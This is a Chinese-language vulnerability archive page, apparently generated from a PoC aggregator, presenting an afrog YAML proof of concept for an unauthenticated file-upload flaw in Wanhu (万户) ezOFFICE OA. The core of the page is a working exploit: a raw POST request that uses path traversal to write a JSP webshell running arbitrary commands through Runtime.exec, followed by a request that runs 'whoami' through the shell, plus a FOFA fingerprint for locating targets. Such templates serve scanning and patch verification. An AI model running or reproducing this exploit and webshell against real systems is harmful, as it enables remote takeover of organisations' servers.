---
title: 'wanhu-oa-attachmentserver-upload-file: 万户 OA 前台无条件 GETSHELL'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: 万户OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-attachmentserver-upload-file.yaml
biupoc_url: https://poc.biu.life/ti/-lw80ldQ8GXWYLRZNX-iZBzkJvYVRJvMEErqdGmKDDMEXo3gtmox-cxzcLufTdeMUa1WFs53tCmXNwlCRK3ysRCODDOhedRHEYi4i8sPP3M4NcMVDGmWuqYz4G1oHpPmGqLZAQ
references:
- https://www.ddpoc.com/DVB-2024-6905.html
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA-fileUpload.controller%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/pocwiki/blob/main/%E4%B8%87%E6%88%B7OA-upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA-fileUpload.controller%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/H1d3r/vulnpocs/blob/main/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA-upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2022-1418795
- https://www1.szu.edu.cn/nc/view.asp?id=290
---

# wanhu-oa-attachmentserver-upload-file: 万户 OA 前台无条件 GETSHELL

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-lw80ldQ8GXWYLRZNX-iZBzkJvYVRJvMEErqdGmKDDMEXo3gtmox-cxzcLufTdeMUa1WFs53tCmXNwlCRK3ysRCODDOhedRHEYi4i8sPP3M4NcMVDGmWuqYz4G1oHpPmGqLZAQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：万户OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

141是控制从什么地方读取，300是控制读取内容的长度app="万户网络-ezOFFICE" && port="7001"

## PoC

```yaml
id: wanhu-oa-attachmentserver-upload-file

info:
  name: 万户 OA 前台无条件 GETSHELL
  author: d4m1ts
  severity: critical
  verified: true
  description: |
    141是控制从什么地方读取，300是控制读取内容的长度
    app="万户网络-ezOFFICE" && port="7001"
  reference:
    - https://rce.ink/index/view/318.go

set:
  hostname: request.url.host
rules:
  r0:
    request:
      raw: |
        POST /defaultroot/public/iWebOfficeSign/attachmentServer.jsp HTTP/1.1
        Host: {{hostname}}
        Content-Type: application/x-www-form-urlencoded

        DBSTEP V3.0     141             0               300             DBSTEP=REJTVEVQ
        OPTION=U0FWRUZJTEU=
        RECORDID=
        isDoc=dHJ1ZQ==
        moduleType=Z292ZG9jdW1lbnQ=
        FILETYPE={{base64("../../upload/html/osias.jsp")}}
        ABCCBANNNNN<% if("osias".equals(request.getParameter("pwd"))){ java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("i")).getInputStream(); int a = -1; byte[] b = new byte[2048]; out.print("<pre>"); while((a=in.read(b))!=-1){ out.println(new String(b)); } out.print("</pre>"); } %>
    expression: true
  r1:
    request:
      method: GET
      path: /defaultroot/upload/html/osias.jsp?pwd=osias&i=whoami
    expression: response.status == 200 && response.body.bcontains(b'ABCCBANNNNN') && response.body.bcontains(b'<pre>')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_wanhu-oa-attachmentserver-upload-file-万户-oa-前台无条件-getshell.yaml`](../../pocs/2025/2025_wanhu-oa-attachmentserver-upload-file-万户-oa-前台无条件-getshell.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-attachmentserver-upload-file.yaml
- https://www.ddpoc.com/DVB-2024-6905.html
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA-fileUpload.controller%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/pocwiki/blob/main/%E4%B8%87%E6%88%B7OA-upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA-fileUpload.controller%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/H1d3r/vulnpocs/blob/main/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA-upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2022-1418795
- https://www1.szu.edu.cn/nc/view.asp?id=290
